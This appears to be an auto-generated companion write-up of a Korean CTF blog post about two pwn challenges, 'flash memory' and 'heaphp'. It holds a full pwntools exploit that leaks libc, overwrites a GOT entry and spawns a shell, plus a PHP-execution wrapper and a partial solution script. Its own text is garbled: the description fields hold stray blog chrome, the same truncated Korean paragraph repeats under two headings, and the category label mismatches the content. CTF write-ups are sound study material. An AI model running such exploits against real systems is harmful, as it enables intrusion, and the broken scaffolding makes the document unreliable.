# Write-Up (pwn)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-135D4321A2B37074`
> Repository: url/orcinus-orca-tistory-com-dbd765a207
> Original path: https://orcinus-orca.tistory.com/275
> Source: https://orcinus-orca.tistory.com/275
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

CIDY 2023. 9. 7. 11:27 System - START System - END

## Concept

CIDY 2023. 9. 7. 11:27 System - START System - END

## Objective

Reproduce the documented solution for Write-Up (pwn) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- flash memory
- flash memory** (command 2)
- heaphp

## Tools

python, pwntools, gdb, file

## Phases

### analysis: **flash memory**

일단 열어보면 가장 먼저 요 작업을 수행하는데, gdb에서 vmmap한 것 같은거(/proc/self/maps)를 한 줄씩 읽어오는거다. 그 중에서도 write권한이 있으며, heap, stack이 아닌 애들 주소를 xorxor함수에 돌려서 암호화해서 출력을 해 준다. 그리고 49c0에 배열로 길이 쭉 저장해놓고, 4940에 주소 쭉 저장해둔다. 그리고 addrs_48c0에는 진짜 주소들을 저장해둔다. write권한이 있는 쪽에 memcpy하기 때문에 주소만 다를 뿐 내부 값은 거의 다 가지고 있다. xorxor함수는 위와 같이 생겼는데, 주소 총 8바이트를 또 각 1비트씩 1인가 0인가 판단하면서 0혹은 0xedb88320을 xor하는데, 이게 내 머리로는 도저히 역연산을 짤 수가 없기 때문에 (브포도 시도해봤는데 경우의 수가 너무 많음) 그냥 대회 끝나고 디코에서 역산 코드를 긁어왔다ㅎ 음 이렇게 생겼는데 디코 글을 보니 이게 crc라는 알고리즘이고 문제 풀 때 이 주소를 완전

```python
def inverse_crc32(h):
    MODULO = 0xEDB88320
    C = 0xFFFFFFFF
    
    k = C ^ int.from_bytes(h, 'big')
    tmp = C
    for i in range(8 * 4):
        tmp = (tmp >> 1) ^ (MODULO if (tmp & 1) else 0)
    k ^= tmp
    
    inv = 0xcbf1acda
    res = 0
    while inv > 0:
        if inv & 1:
            res ^= k
        k = (k >> 1) ^ (MODULO if (k & 1) else 0)  
        inv >>= 1
        
    return int.to_bytes(res, 4, 'little')
```

### analysis: **flash memory** (command 2)

일단 열어보면 가장 먼저 요 작업을 수행하는데, gdb에서 vmmap한 것 같은거(/proc/self/maps)를 한 줄씩 읽어오는거다. 그 중에서도 write권한이 있으며, heap, stack이 아닌 애들 주소를 xorxor함수에 돌려서 암호화해서 출력을 해 준다. 그리고 49c0에 배열로 길이 쭉 저장해놓고, 4940에 주소 쭉 저장해둔다. 그리고 addrs_48c0에는 진짜 주소들을 저장해둔다. write권한이 있는 쪽에 memcpy하기 때문에 주소만 다를 뿐 내부 값은 거의 다 가지고 있다. xorxor함수는 위와 같이 생겼는데, 주소 총 8바이트를 또 각 1비트씩 1인가 0인가 판단하면서 0혹은 0xedb88320을 xor하는데, 이게 내 머리로는 도저히 역연산을 짤 수가 없기 때문에 (브포도 시도해봤는데 경우의 수가 너무 많음) 그냥 대회 끝나고 디코에서 역산 코드를 긁어왔다ㅎ 음 이렇게 생겼는데 디코 글을 보니 이게 crc라는 알고리즘이고 문제 풀 때 이 주소를 완전

```python
from pwn import *

def load():
    p.sendlineafter(b":> ", str(1).encode())
    
def alloc(key, size):
    p.sendlineafter(b":> ", str(2).encode())
    p.sendafter(b"PrivKey :> ", key)
    p.sendlineafter(b"Size :> ", str(size).encode())
    p.recvuntil(b"Your Map: ")
    addr = int(p.recvline()[:-1], 16)
    return addr

def read(idx):
    p.sendlineafter(b":> ", str(3).encode())
    p.sendlineafter(b"Index :>", str(idx).encode())
    
def write(idx, data):
    p.sendlineafter(b":> ", str(4).encode())
    p.sendlineafter(b"Index :>", str(idx).encode())
    p.send(data)

def inverse_crc32(h):
    MODULO = 0xEDB88320
    C = 0xFFFFFFFF
    
    k = C ^ h
    tmp = C
    for i in range(8 * 4):
        tmp = (tmp >> 1) ^ (MODULO if (tmp & 1) else 0)
    k ^= tmp
    
    inv = 0xcbf1acda
    res = 0
    while inv > 0:
        if inv & 1:
            res ^= k
        k = (k >> 1) ^ (MODULO if (k & 1) else 0)  
        inv >>= 1
    return res

p = remote("{target_ip}", 10002)
#p = process("./app")
e = ELF("./app")
saved = []
addrs = []
for i in range(6):
    p.recvuntil(b"Saved : ")
    xored = int(p.recvline()[:-1], 16)
    saved.append(xored)
    addrs.append(inverse_crc32(xored >> 12))
    
print("[+] CODE_CRC : " + hex(saved[0]))
print("[+] COLLISION : " + hex(addrs[0]))
mmap = alloc(p32(addrs[0]), 0x1000)
print("[+] mapped : ", hex(mmap))

read(e.got['fopen'] - 0x4000)
libc_base = u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00")) - 0x7f6b0
print(hex(libc_base))
read(0x98)
code_base = u64(p.recvn(7)[1:].ljust(8, b"\x00")) - 0x4098
print(hex(code_base))

write(e.got['strlen'] - 0x4000, p64(libc_base + 0x50d60))
load()
p.sendlineafter(b":> ", str(2).encode())
p.sendafter(b"PrivKey :> ", "/bin/sh\x00")
p.sendlineafter(b"Size :> ", str(100).encode())

p.interactive()
```

### analysis: **heaphp**

우선 문제 코드는 위와 같다. php스크립트를 입력으로 받아서 실행해주는 간단한 코드이다. 문제 파일에 포함된 heaphp.so를 보면 다음과 같은 extension들을 이용할 수 있다. add, view, edit, list, delete.. 전형적인 힙 문제의 구조이다. 우선 위 함수들을 살펴보자. 군데군데 쓸모 없는 레이블이랑 이런 함수들..검색해보니 php에서 쓰이는 함수인 것 같다. 뭐 이런저런 조건문들은 곁가지로 그냥 무시해도 되는 것 같다. add_note 우선 note*라는게 정의되어 있는 모양이고, notes[]가 전역에 존재한다. v8은 인덱스이고 앞에서부터 탐색해서 없는 곳에 할당해준다. 그리고 emalloc은 php내부 api인데, 결국 내부적으로 메모리를 동적할당 하도록 되어 있다. 암튼 48사이즈로 할당한 포인터를 notes[idx]에 저장하고 size부분에 strlen을 넣어둔다. strlen은 v6 + 24를 기준으로 재는데 뭔지 모르겠음. 그리고 con

```python
#!/usr/bin/env python3
import tempfile
import pathlib
import os

os.chdir(pathlib.Path(__file__).parent.resolve())

with tempfile.NamedTemporaryFile() as tmp:
	print('Send the file: (ended with "\\n-- EOF --\\n"):')
	s = input()
	while(s != '-- EOF --'):
		tmp.write((s+'\n').encode())
		s = input()
	tmp.flush()
	os.system('timeout -s9 3 php -c /home/pwn/php.ini ' + tmp.name)
```

**Expected:** $ gdb php8.1
gef➤  pie breakpoint 0x123559
gef➤  pie run -c ./php.ini ./sol.php
gef➤  b * write
...

...

...
<?php
    function dechex($dec){
        switch($dec){
            case 0:
                return "0";
            case 1:
                return "1";
            case 2:
                return "2";
            case 3:
                return "3";
            case 4:
                return "4";
            case 5:
                return "5";
            case 6:
                return "6";
            case 7:
                return "7";
            case 8:

## Source

- Repository: `url/orcinus-orca-tistory-com-dbd765a207`
- Path: `https://orcinus-orca.tistory.com/275`
- Commit: ``
- URL: https://orcinus-orca.tistory.com/275

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
